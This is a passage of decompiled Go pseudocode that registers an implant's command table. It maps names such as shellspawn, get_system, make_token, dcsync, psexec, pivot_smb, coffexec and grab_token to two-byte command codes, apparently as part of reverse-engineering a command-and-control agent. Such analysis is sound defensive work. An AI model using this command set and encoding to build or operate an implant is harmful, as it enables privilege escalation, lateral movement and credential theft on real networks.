    v46 = runtime.gcWriteBarrier2();
    v45 = (uint8 *)v432;
    *v46 = v432;
    v46[1] = *v44;
  }
  else
  {
    v45 = (uint8 *)v432;
  }
  *v44 = v45;
  v431 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v431 = 8489;
  v47 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "sleep", 5);
  v47[1] = (_BYTE *)&unk_2;
  v47[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v49 = runtime.gcWriteBarrier2();
    v48 = (uint8 *)v431;
    *v49 = v431;
    v49[1] = *v47;
  }
  else
  {
    v48 = (uint8 *)v431;
  }
  *v47 = v48;
  v430 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v430 = 4409;
  v50 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, &unk_84C041, 2);
  v50[1] = (_BYTE *)&unk_2;
  v50[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v52 = runtime.gcWriteBarrier2();
    v51 = (uint8 *)v430;
    *v52 = v430;
    v52[1] = *v50;
  }
  else
  {
    v51 = (uint8 *)v430;
  }
  *v50 = v51;
  v429 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v429 = -22267;
  v53 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, &unk_84C043, 2);
  v53[1] = (_BYTE *)&unk_2;
  v53[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v55 = runtime.gcWriteBarrier2();
    v54 = (uint8 *)v429;
    *v55 = v429;
    v55[1] = *v53;
  }
  else
  {
    v54 = (uint8 *)v429;
  }
  *v53 = v54;
  v428 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v428 = -25724;
  v56 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, &unk_84C045, 2);
  v56[1] = (_BYTE *)&unk_2;
  v56[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v58 = runtime.gcWriteBarrier2();
    v57 = (uint8 *)v428;
    *v58 = v428;
    v58[1] = *v56;
  }
  else
  {
    v57 = (uint8 *)v428;
  }
  *v56 = v57;
  v427 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v427 = -5741;
  v59 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, &unk_84C047, 2);
  v59[1] = (_BYTE *)&unk_2;
  v59[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v61 = runtime.gcWriteBarrier2();
    v60 = (uint8 *)v427;
    *v61 = v427;
    v61[1] = *v59;
  }
  else
  {
    v60 = (uint8 *)v427;
  }
  *v59 = v60;
  v426 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v426 = 16225;
  v62 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "mkdir", 5);
  v62[1] = (_BYTE *)&unk_2;
  v62[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v64 = runtime.gcWriteBarrier2();
    v63 = (uint8 *)v426;
    *v64 = v426;
    v64[1] = *v62;
  }
  else
  {
    v63 = (uint8 *)v426;
  }
  *v62 = v63;
  v425 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v425 = -28864;
  v65 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "rmdir", 5);
  v65[1] = (_BYTE *)&unk_2;
  v65[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v67 = runtime.gcWriteBarrier2();
    v66 = (uint8 *)v425;
    *v67 = v425;
    v67[1] = *v65;
  }
  else
  {
    v66 = (uint8 *)v425;
  }
  *v65 = v66;
  v424 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v424 = 2610;
  v68 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, &unk_84C049, 2);
  v68[1] = (_BYTE *)&unk_2;
  v68[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v70 = runtime.gcWriteBarrier2();
    v69 = (uint8 *)v424;
    *v70 = v424;
    v70[1] = *v68;
  }
  else
  {
    v69 = (uint8 *)v424;
  }
  *v68 = v69;
  v423 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v423 = -22183;
  v71 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, &unk_84C108, 3);
  v71[1] = (_BYTE *)&unk_2;
  v71[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v73 = runtime.gcWriteBarrier2();
    v72 = (uint8 *)v423;
    *v73 = v423;
    v73[1] = *v71;
  }
  else
  {
    v72 = (uint8 *)v423;
  }
  *v71 = v72;
  v422 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v422 = -2684;
  v74 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "runas", 5);
  v74[1] = (_BYTE *)&unk_2;
  v74[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v76 = runtime.gcWriteBarrier2();
    v75 = (uint8 *)v422;
    *v76 = v422;
    v76[1] = *v74;
  }
  else
  {
    v75 = (uint8 *)v422;
  }
  *v74 = v75;
  v421 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v421 = -1639;
  v77 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "make_token", 10);
  v77[1] = (_BYTE *)&unk_2;
  v77[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v79 = runtime.gcWriteBarrier2();
    v78 = (uint8 *)v421;
    *v79 = v421;
    v79[1] = *v77;
  }
  else
  {
    v78 = (uint8 *)v421;
  }
  *v77 = v78;
  v420 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v420 = -5712;
  v80 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, &unk_84C1A7, 3);
  v80[1] = (_BYTE *)&unk_2;
  v80[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v82 = runtime.gcWriteBarrier2();
    v81 = (uint8 *)v420;
    *v82 = v420;
    v82[1] = *v80;
  }
  else
  {
    v81 = (uint8 *)v420;
  }
  *v80 = v81;
  v419 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v419 = -5184;
  v83 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "kill", 4);
  v83[1] = (_BYTE *)&unk_2;
  v83[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v85 = runtime.gcWriteBarrier2();
    v84 = (uint8 *)v419;
    *v85 = v419;
    v85[1] = *v83;
  }
  else
  {
    v84 = (uint8 *)v419;
  }
  *v83 = v84;
  v418 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v418 = -16688;
  v86 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "shellspawn", 10);
  v86[1] = (_BYTE *)&unk_2;
  v86[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v88 = runtime.gcWriteBarrier2();
    v87 = (uint8 *)v418;
    *v88 = v418;
    v88[1] = *v86;
  }
  else
  {
    v87 = (uint8 *)v418;
  }
  *v86 = v87;
  v417 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v417 = -25120;
  v89 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, &unk_84C001, 2);
  v89[1] = (_BYTE *)&unk_2;
  v89[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v91 = runtime.gcWriteBarrier2();
    v90 = (uint8 *)v417;
    *v91 = v417;
    v91[1] = *v89;
  }
  else
  {
    v90 = (uint8 *)v417;
  }
  *v89 = v90;
  v416 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v416 = 27566;
  v92 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "get_system", 10);
  v92[1] = (_BYTE *)&unk_2;
  v92[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v94 = runtime.gcWriteBarrier2();
    v93 = (uint8 *)v416;
    *v94 = v416;
    v94[1] = *v92;
  }
  else
  {
    v93 = (uint8 *)v416;
  }
  *v92 = v93;
  v415 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v415 = 28473;
  v95 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "system_exec", 11);
  v95[1] = (_BYTE *)&unk_2;
  v95[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v97 = runtime.gcWriteBarrier2();
    v96 = (uint8 *)v415;
    *v97 = v415;
    v97[1] = *v95;
  }
  else
  {
    v96 = (uint8 *)v415;
  }
  *v95 = v96;
  v414 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v414 = -3111;
  v98 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "psreflect", 9);
  v98[1] = (_BYTE *)&unk_2;
  v98[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v100 = runtime.gcWriteBarrier2();
    v99 = (uint8 *)v414;
    *v100 = v414;
    v100[1] = *v98;
  }
  else
  {
    v99 = (uint8 *)v414;
  }
  *v98 = v99;
  v413 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v413 = 16340;
  v101 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "loadr", 5);
  v101[1] = (_BYTE *)&unk_2;
  v101[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v103 = runtime.gcWriteBarrier2();
    v102 = (uint8 *)v413;
    *v103 = v413;
    v103[1] = *v101;
  }
  else
  {
    v102 = (uint8 *)v413;
  }
  *v101 = v102;
  v412 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v412 = 11380;
  v104 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "download", 8);
  v104[1] = (_BYTE *)&unk_2;
  v104[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v106 = runtime.gcWriteBarrier2();
    v105 = (uint8 *)v412;
    *v106 = v412;
    v106[1] = *v104;
  }
  else
  {
    v105 = (uint8 *)v412;
  }
  *v104 = v105;
  v411 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v411 = -25535;
  v107 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "screenshot", 10);
  v107[1] = (_BYTE *)&unk_2;
  v107[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v109 = runtime.gcWriteBarrier2();
    v108 = (uint8 *)v411;
    *v109 = v411;
    v109[1] = *v107;
  }
  else
  {
    v108 = (uint8 *)v411;
  }
  *v107 = v108;
  v410 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v410 = 27702;
  v110 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, &unk_84C1AA, 3);
  v110[1] = (_BYTE *)&unk_2;
  v110[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v112 = runtime.gcWriteBarrier2();
    v111 = (uint8 *)v410;
    *v112 = v410;
    v112[1] = *v110;
  }
  else
  {
    v111 = (uint8 *)v410;
  }
  *v110 = v111;
  v409 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v409 = -19368;
  v113 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "scquery", 7);
  v113[1] = (_BYTE *)&unk_2;
  v113[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v115 = runtime.gcWriteBarrier2();
    v114 = (uint8 *)v409;
    *v115 = v409;
    v115[1] = *v113;
  }
  else
  {
    v114 = (uint8 *)v409;
  }
  *v113 = v114;
  v408 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v408 = 5025;
  v116 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "upload", 6);
  v116[1] = (_BYTE *)&unk_2;
  v116[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v118 = runtime.gcWriteBarrier2();
    v117 = (uint8 *)v408;
    *v118 = v408;
    v118[1] = *v116;
  }
  else
  {
    v117 = (uint8 *)v408;
  }
  *v116 = v117;
  v407 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v407 = 27034;
  v119 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "pivot_tcp", 9);
  v119[1] = (_BYTE *)&unk_2;
  v119[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v121 = runtime.gcWriteBarrier2();
    v120 = (uint8 *)v407;
    *v121 = v407;
    v121[1] = *v119;
  }
  else
  {
    v120 = (uint8 *)v407;
  }
  *v119 = v120;
  v406 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v406 = 15437;
  v122 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "pivot_smb", 9);
  v122[1] = (_BYTE *)&unk_2;
  v122[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v124 = runtime.gcWriteBarrier2();
    v123 = (uint8 *)v406;
    *v124 = v406;
    v124[1] = *v122;
  }
  else
  {
    v123 = (uint8 *)v406;
  }
  *v122 = v123;
  v405 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v405 = -457;
  v125 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "psexec", 6);
  v125[1] = (_BYTE *)&unk_2;
  v125[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v127 = runtime.gcWriteBarrier2();
    v126 = (uint8 *)v405;
    *v127 = v405;
    v127[1] = *v125;
  }
  else
  {
    v126 = (uint8 *)v405;
  }
  *v125 = v126;
  v404 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v404 = -26647;
  v128 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "sccreate", 8);
  v128[1] = (_BYTE *)&unk_2;
  v128[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v130 = runtime.gcWriteBarrier2();
    v129 = (uint8 *)v404;
    *v130 = v404;
    v130[1] = *v128;
  }
  else
  {
    v129 = (uint8 *)v404;
  }
  *v128 = v129;
  v403 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v403 = -1421;
  v131 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "scdelete", 8);
  v131[1] = (_BYTE *)&unk_2;
  v131[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v133 = runtime.gcWriteBarrier2();
    v132 = (uint8 *)v403;
    *v133 = v403;
    v133[1] = *v131;
  }
  else
  {
    v132 = (uint8 *)v403;
  }
  *v131 = v132;
  v402 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v402 = 15166;
  v134 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "scdivert", 8);
  v134[1] = (_BYTE *)&unk_2;
  v134[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v136 = runtime.gcWriteBarrier2();
    v135 = (uint8 *)v402;
    *v136 = v402;
    v136[1] = *v134;
  }
  else
  {
    v135 = (uint8 *)v402;
  }
  *v134 = v135;
  v401 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v401 = -14750;
  v137 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "psgrep", 6);
  v137[1] = (_BYTE *)&unk_2;
  v137[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v139 = runtime.gcWriteBarrier2();
    v138 = (uint8 *)v401;
    *v139 = v401;
    v139[1] = *v137;
  }
  else
  {
    v138 = (uint8 *)v401;
  }
  *v137 = v138;
  v400 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v400 = -6767;
  v140 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "portscan", 8);
  v140[1] = (_BYTE *)&unk_2;
  v140[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v142 = runtime.gcWriteBarrier2();
    v141 = (uint8 *)v400;
    *v142 = v400;
    v142[1] = *v140;
  }
  else
  {
    v141 = (uint8 *)v400;
  }
  *v140 = v141;
  v399 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v399 = -26495;
  v143 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "dcsync", 6);
  v143[1] = (_BYTE *)&unk_2;
  v143[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v145 = runtime.gcWriteBarrier2();
    v144 = (uint8 *)v399;
    *v145 = v399;
    v145[1] = *v143;
  }
  else
  {
    v144 = (uint8 *)v399;
  }
  *v143 = v144;
  v398 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v398 = 18771;
  v146 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "netshares", 9);
  v146[1] = (_BYTE *)&unk_2;
  v146[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v148 = runtime.gcWriteBarrier2();
    v147 = (uint8 *)v398;
    *v148 = v398;
    v148[1] = *v146;
  }
  else
  {
    v147 = (uint8 *)v398;
  }
  *v146 = v147;
  v397 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v397 = 21011;
  v149 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "wmiquery", 8);
  v149[1] = (_BYTE *)&unk_2;
  v149[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v151 = runtime.gcWriteBarrier2();
    v150 = (uint8 *)v397;
    *v151 = v397;
    v151[1] = *v149;
  }
  else
  {
    v150 = (uint8 *)v397;
  }
  *v149 = v150;
  v396 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v396 = -9821;
  v152 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "crisis_monitor", 14);
  v152[1] = (_BYTE *)&unk_2;
  v152[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v154 = runtime.gcWriteBarrier2();
    v153 = (uint8 *)v396;
    *v154 = v396;
    v154[1] = *v152;
  }
  else
  {
    v153 = (uint8 *)v396;
  }
  *v152 = v153;
  v395 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v395 = -32281;
  v155 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "grab_token", 10);
  v155[1] = (_BYTE *)&unk_2;
  v155[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v157 = runtime.gcWriteBarrier2();
    v156 = (uint8 *)v395;
    *v157 = v395;
    v157[1] = *v155;
  }
  else
  {
    v156 = (uint8 *)v395;
  }
  *v155 = v156;
  v394 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v394 = -1962;
  v158 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "impersonate", 11);
  v158[1] = (_BYTE *)&unk_2;
  v158[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v160 = runtime.gcWriteBarrier2();
    v159 = (uint8 *)v394;
    *v160 = v394;
    v160[1] = *v158;
  }
  else
  {
    v159 = (uint8 *)v394;
  }
  *v158 = v159;
  v393 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v393 = -13498;
  v161 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "vault_remove", 12);
  v161[1] = (_BYTE *)&unk_2;
  v161[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v163 = runtime.gcWriteBarrier2();
    v162 = (uint8 *)v393;
    *v163 = v393;
    v163[1] = *v161;
  }
  else
  {
    v162 = (uint8 *)v393;
  }
  *v161 = v162;
  v392 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v392 = 18738;
  v164 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "coffexec", 8);
  v164[1] = (_BYTE *)&unk_2;
  v164[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v166 = runtime.gcWriteBarrier2();
    v165 = (uint8 *)v392;
    *v166 = v392;
    v166[1] = *v164;
  }
  else
  {
    v165 = (uint8 *)v392;
  }
  *v164 = v165;
  v391 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v391 = 25746;
  v167 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "list_modules", 12);
  v167[1] = (_BYTE *)&unk_2;
  v167[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v169 = runtime.gcWriteBarrier2();
    v168 = (uint8 *)v391;
    *v169 = v391;
    v169[1] = *v167;
  }
  else
  {
    v168 = (uint8 *)v391;
  }
  *v167 = v168;
  v390 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v390 = 29512;
  v170 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "suspended_run", 13);
  v170[1] = (_BYTE *)&unk_2;
  v170[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v172 = runtime.gcWriteBarrier2();
    v171 = (uint8 *)v390;
    *v172 = v390;
    v172[1] = *v170;
  }
  else
  {
    v171 = (uint8 *)v390;
  }
  *v170 = v171;
  v389 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v389 = -32700;
  v173 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "sharpinline", 11);
  v173[1] = (_BYTE *)&unk_2;
  v173[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v175 = runtime.gcWriteBarrier2();
    v174 = (uint8 *)v389;
    *v175 = v389;
    v175[1] = *v173;
  }
  else
  {
    v174 = (uint8 *)v389;
  }
  *v173 = v174;
  v388 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v388 = 18740;
  v176 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "shadowcloak", 11);
  v176[1] = (_BYTE *)&unk_2;
  v176[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v178 = runtime.gcWriteBarrier2();
    v177 = (uint8 *)v388;
    *v178 = v388;
    v178[1] = *v176;
  }
  else
  {
    v177 = (uint8 *)v388;
  }
  *v176 = v177;
  v387 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v387 = 13398;
  v179 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "scstart", 7);
  v179[1] = (_BYTE *)&unk_2;
  v179[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v181 = runtime.gcWriteBarrier2();
    v180 = (uint8 *)v387;
    *v181 = v387;
    v181[1] = *v179;
  }
  else
  {
    v180 = (uint8 *)v387;
  }
  *v179 = v180;
  v386 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v386 = -19655;
  v182 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "netstat", 7);
  v182[1] = (_BYTE *)&unk_2;
  v182[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v184 = runtime.gcWriteBarrier2();
    v183 = (uint8 *)v386;
    *v184 = v386;
    v184[1] = *v182;
  }
  else
  {
    v183 = (uint8 *)v386;
  }
  *v182 = v183;
  v385 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v385 = -11238;
  v185 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "routes", 6);
  v185[1] = (_BYTE *)&unk_2;
  v185[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v187 = runtime.gcWriteBarrier2();
    v186 = (uint8 *)v385;
    *v187 = v385;
    v187[1] = *v185;
  }
  else
  {
    v186 = (uint8 *)v385;
  }
  *v185 = v186;
  v384 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v384 = -16742;
  v188 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "local_sessions", 14);
  v188[1] = (_BYTE *)&unk_2;
  v188[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v190 = runtime.gcWriteBarrier2();
    v189 = (uint8 *)v384;
    *v190 = v384;
    v190[1] = *v188;
  }
  else
  {
    v189 = (uint8 *)v384;
  }
  *v188 = v189;
  v383 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v383 = -18034;
  v191 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "query_session", 13);
  v191[1] = (_BYTE *)&unk_2;
  v191[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v193 = runtime.gcWriteBarrier2();
    v192 = (uint8 *)v383;
    *v193 = v383;
    v193[1] = *v191;
  }
  else
  {
    v192 = (uint8 *)v383;
  }
  *v191 = v192;
  v382 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v382 = 30073;
  v194 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "sentinel", 8);
  v194[1] = (_BYTE *)&unk_2;
  v194[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v196 = runtime.gcWriteBarrier2();
    v195 = (uint8 *)v382;
    *v196 = v382;
    v196[1] = *v194;
  }
  else
  {
    v195 = (uint8 *)v382;
  }
  *v194 = v195;
  v381 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v381 = -18022;
  v197 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "passpol", 7);
  v197[1] = (_BYTE *)&unk_2;
  v197[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v199 = runtime.gcWriteBarrier2();
    v198 = (uint8 *)v381;
    *v199 = v381;
    v199[1] = *v197;
  }
  else
  {
    v198 = (uint8 *)v381;
  }
  *v197 = v198;
  v380 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v380 = 14519;
  v200 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "dnscache", 8);
  v200[1] = (_BYTE *)&unk_2;
  v200[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v202 = runtime.gcWriteBarrier2();
    v201 = (uint8 *)v380;
    *v202 = v380;
    v202[1] = *v200;
  }
  else
  {
    v201 = (uint8 *)v380;
  }
  *v200 = v201;
  v379 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v379 = 21064;
  v203 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "sysinfo", 7);
  v203[1] = (_BYTE *)&unk_2;
  v203[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v205 = runtime.gcWriteBarrier2();
    v204 = (uint8 *)v379;
    *v205 = v379;
    v205[1] = *v203;
  }
  else
  {
    v204 = (uint8 *)v379;
  }
  *v203 = v204;
  v378 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v378 = 24885;
  v206 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "windowlist", 10);
  v206[1] = (_BYTE *)&unk_2;
